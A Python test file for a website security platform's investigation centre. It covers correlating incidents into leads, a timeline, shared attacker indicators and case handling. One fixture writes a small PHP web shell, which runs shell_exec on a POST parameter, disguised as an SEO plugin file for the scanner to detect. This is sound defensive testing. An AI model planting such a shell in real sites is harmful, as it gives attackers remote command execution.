"""Phase 6: Investigation Centre - unified timeline, correlated leads with explained links and hypotheses, shared
indicators across an organisation's websites (and across organisations for staff, counts only), and cases with
notes, conclusion and an entry-point investigation."""

from __future__ import annotations

import uuid
from datetime import timedelta

import pytest
from sqlalchemy import select

from app.db.base import utcnow
from app.db.session import platform_session, tenant_session
from app.models import InvestigationCase, VulnerabilityFinding, Website
from app.services import incidents as incident_svc
from app.services import investigation
from app.services.incidents import DetectionSpec, EvidenceSpec
from app.services.investigation_centre import correlate
from tests.test_monitoring_flow import _connect, _scan, _website
from tests.test_security import _staff

ATTACKER = "203.0.113.77"
BACKDOOR = "wp-content/plugins/seo-tools/seo.php"


def _e(i, kind="incident", at=None, site="w1", sev="high", paths=(), ips=(), hashes=(), component=None, rule="",
       correlate=True):
    return {"id": f"{kind}:{i}", "kind": kind, "at": at or utcnow(), "website_id": site, "website": site,
            "severity": sev, "title": f"t{i}", "detail": "", "paths": list(paths), "ips": list(ips),
            "hashes": list(hashes), "component": component, "correlate": correlate, "status": "new", "rule": rule}


# ---------------------------------------------------------------- correlation (unit)


def test_correlation_links_and_explains():
    now = utcnow()
    events = [
        _e(1, "code_risk", paths=[BACKDOOR], component=["plugin", "seo-tools"]),
        _e(2, "vulnerability", component=["plugin", "seo-tools"], sev="critical"),
        _e(3, paths=[BACKDOOR], ips=[ATTACKER], rule="log:flagged_file_accessed"),
        _e(4, ips=[ATTACKER]),                                   # same address, same site -> linked
        _e(5, ips=[ATTACKER], site="w2"),                        # same address, other site -> not linked here
        _e(6, at=now - timedelta(days=3), paths=["a.php"]),      # alone -> no lead
        _e(7, at=now - timedelta(days=5), sev="critical", paths=["b.php"]),
        _e(8, at=now - timedelta(days=5, minutes=-10), sev="high", paths=["c.php"]),  # 10 min after 7 -> linked
        _e(9, sev="critical", paths=[BACKDOOR], correlate=False),  # e.g. an availability incident: never linked
    ]
    leads = correlate(events)
    assert len(leads) == 2
    main = leads[0]
    assert {m["id"] for m in main["members"]} == {"code_risk:1", "vulnerability:2", "incident:3", "incident:4"}
    assert main["hypothesis"]["kind"] == "vulnerable_component" and "seo-tools" in main["title"]
    assert any("vulnerable plugin seo-tools" in r for r in main["reasons"])
    assert any(r.startswith("same address") for r in main["reasons"])
    timed = leads[1]
    assert {m["id"] for m in timed["members"]} == {"incident:7", "incident:8"}
    assert timed["reasons"] == ["serious findings within 30 minutes of each other"]
    assert correlate(events)[0]["key"] == main["key"], "lead keys are stable"


def test_hypotheses():
    pw = correlate([_e(1, ips=["1.2.3.4"], rule="log:login_bruteforce_success"), _e(2, ips=["1.2.3.4"])])
    assert pw[0]["hypothesis"]["kind"] == "password"
    persist = correlate([_e(1, "persistence", paths=[".htaccess"]), _e(2, "file_change", paths=[".htaccess"])])
    assert persist[0]["hypothesis"]["kind"] == "persistence"
    other = correlate([_e(1, paths=["x"]), _e(2, paths=["x"])])
    assert other[0]["hypothesis"]["kind"] == "related" and other[0]["hypothesis"]["confidence"] == "low"


# ---------------------------------------------------------------- end to end


def _log_incident(db, website: Website, ip: str, path: str | None, rule: str = "flagged_file_accessed"):
    spec = DetectionSpec(
        tenant_id=website.tenant_id, website_id=website.id, title=f"Log finding {rule}", summary="From the access log.",
        category="log_activity", finding_class="suspected_compromise", severity="critical", confidence="high",
        detection_source="access_log", rule_key=f"log:{rule}", dedupe_key=f"log:{website.id}:{rule}:{ip}",
        recommended_action="Investigate.",
        affected_resources=([{"type": "file", "path": path}] if path else []) + [{"type": "ip_address", "value": ip}],
        evidence=[EvidenceSpec("log_event", "access_log", "hosting_access_log", {"addresses": [ip]}, None)])
    incident_svc.raise_detection(db, spec)


@pytest.fixture
def scenario(alice, sftp_server, sftp_root, monkeypatch):
    sess, tid = alice
    web = sftp_root / "public_html"
    (web / "wp-content/plugins/seo-tools").mkdir(parents=True)
    (web / BACKDOOR).write_text("<?php\nfunction seo_ping() {\n  $c = $_POST['q'];\n  echo shell_exec($c);\n}\n")
    acct = _connect(sess, tid, sftp_server)
    wid = _website(sess, tid, acct)
    wid2 = _website(sess, tid, acct, name="Shop", url="https://shop.alpha-site.com/")
    assert _scan(sess, tid, wid) == ["succeeded"]
    with platform_session() as db:
        w, w2 = db.get(Website, wid), db.get(Website, wid2)
        db.add(VulnerabilityFinding(tenant_id=w.tenant_id, website_id=w.id, product="wordpress-plugin", root="",
                                    slug="seo-tools", source="wordfence", external_id="wf-1",
                                    title="SEO Tools <= 2.0 - Arbitrary File Upload", cve="CVE-2026-1111",
                                    cvss_score=9.8, severity="critical", confidence="confirmed",
                                    installed_version="2.0", patched_versions=["2.1"], references=[], status="open"))
        _log_incident(db, w, ATTACKER, BACKDOOR)
        _log_incident(db, w2, ATTACKER, None, rule="login_bruteforce")
        db.commit()

    def run_now(inv_id):
        with platform_session() as db:
            investigation.run(db, inv_id)
            db.commit()

    monkeypatch.setattr(investigation, "dispatch", run_now)
    return {"sess": sess, "tid": tid, "wid": wid, "wid2": wid2}


def _get(sess, tid, path, **params):
    r = sess.get(f"/api/v1/tenants/{tid}/investigation-centre/{path}", params=params)
    assert r.status_code == 200, r.text
    return r.json()


def test_centre_timeline_leads_indicators_and_cases(scenario, bob):
    s = scenario
    sess, tid = s["sess"], s["tid"]

    tl = _get(sess, tid, "timeline")["items"]
    kinds = {e["kind"] for e in tl}
    assert {"incident", "code_risk", "vulnerability"} <= kinds
    assert tl == sorted(tl, key=lambda e: e["at"], reverse=True)
    only = _get(sess, tid, "timeline", kind="vulnerability", website_id=s["wid"])["items"]
    assert only and all(e["kind"] == "vulnerability" for e in only)

    leads = _get(sess, tid, "leads", website_id=s["wid"])["items"]
    lead = next(g for g in leads if g["hypothesis"]["kind"] == "vulnerable_component")
    member_kinds = {m["kind"] for m in lead["members"]}
    assert {"code_risk", "vulnerability", "incident"} <= member_kinds
    assert "Attack through the vulnerable plugin seo-tools" == lead["title"]
    assert any("same file" in r for r in lead["reasons"]) and lead["case"] is None

    shared = _get(sess, tid, "indicators")["items"]
    addr = next(i for i in shared if i["type"] == "address" and i["value"] == ATTACKER)
    assert sorted(addr["websites"]) == ["Shop", "Site"]

    # Open a case from the lead; opening it again returns the same case.
    base = f"/api/v1/tenants/{tid}/investigation-centre/cases"
    r = sess.post(base, json={"lead_key": lead["key"]})
    assert r.status_code == 201, r.text
    case = r.json()
    assert case["reference"] == "CASE-0001" and case["hypothesis"]["kind"] == "vulnerable_component"
    assert case["website_id"] == s["wid"] and len(case["member_list"]) == len(lead["members"])
    assert sess.post(base, json={"lead_key": lead["key"]}).json()["id"] == case["id"]
    again = next(g for g in _get(sess, tid, "leads")["items"] if g["key"] == lead["key"])
    assert again["case"]["reference"] == "CASE-0001"

    # Notes, investigation, conclusion.
    r = sess.post(f"{base}/{case['id']}/notes", json={"body": "Plugin was installed from a nulled zip."})
    assert r.json()["notes"][0]["text"].startswith("Plugin was installed")
    r = sess.post(f"{base}/{case['id']}/investigation")
    assert r.status_code == 202, r.text
    inv = sess.get(f"{base}/{case['id']}").json()["investigation"]
    assert inv["status"] == "done" and "hypotheses" in inv["result"]
    assert sess.patch(f"{base}/{case['id']}", json={"status": "closed"}).status_code == 422, "conclusion first"
    r = sess.patch(f"{base}/{case['id']}", json={"status": "closed", "conclusion": "Nulled plugin; removed, cleaned."})
    assert r.status_code == 200 and r.json()["status"] == "closed" and r.json()["closed_at"]
    assert [c["reference"] for c in sess.get(base, params={"status": "closed"}).json()["items"]] == ["CASE-0001"]

    # Hand-picked case; unknown members are refused.
    ids = [e["id"] for e in only]
    r = sess.post(base, json={"member_ids": ids, "title": "Vulnerabilities to patch", "website_id": s["wid"]})
    assert r.status_code == 201 and r.json()["reference"] == "CASE-0002"
    assert sess.post(base, json={"member_ids": [f"incident:{uuid.uuid4()}"], "title": "x"}).status_code == 422

    # Isolation.
    bsess, btid = bob
    assert bsess.get(f"/api/v1/tenants/{btid}/investigation-centre/leads").json()["items"] == []
    assert bsess.get(f"/api/v1/tenants/{btid}/investigation-centre/cases/{case['id']}").status_code == 404
    assert bsess.get(f"/api/v1/tenants/{tid}/investigation-centre/timeline").status_code in (403, 404)
    assert bsess.get(f"/api/v1/tenants/{btid}/investigation-centre/timeline",
                     params={"website_id": s["wid"]}).status_code == 404
    with tenant_session(btid) as db:
        assert db.execute(select(InvestigationCase)).first() is None


def test_staff_see_cross_organisation_indicators_as_counts(scenario, bob):
    with platform_session() as db:
        _, btid = bob
        other = Website(tenant_id=btid, name="Bob site", url="https://bob.example.com/", hostname="bob.example.com")
        db.add(other)
        db.flush()
        _log_incident(db, other, ATTACKER, None, rule="login_bruteforce")
        db.commit()
    staff = _staff("soc@trustdata.example.com", ["soc_analyst"])
    body = staff.get("/api/v1/ops/investigation-centre").json()
    ind = next(i for i in body["indicators"] if i["value"] == ATTACKER)
    assert ind["organisations"] == 2 and ind["websites"] == 3
    assert "tenant" not in ind and "websites_list" not in ind, "counts only"
    assert _staff("billing2@trustdata.example.com", ["billing_admin"]).get(
        "/api/v1/ops/investigation-centre").status_code == 403
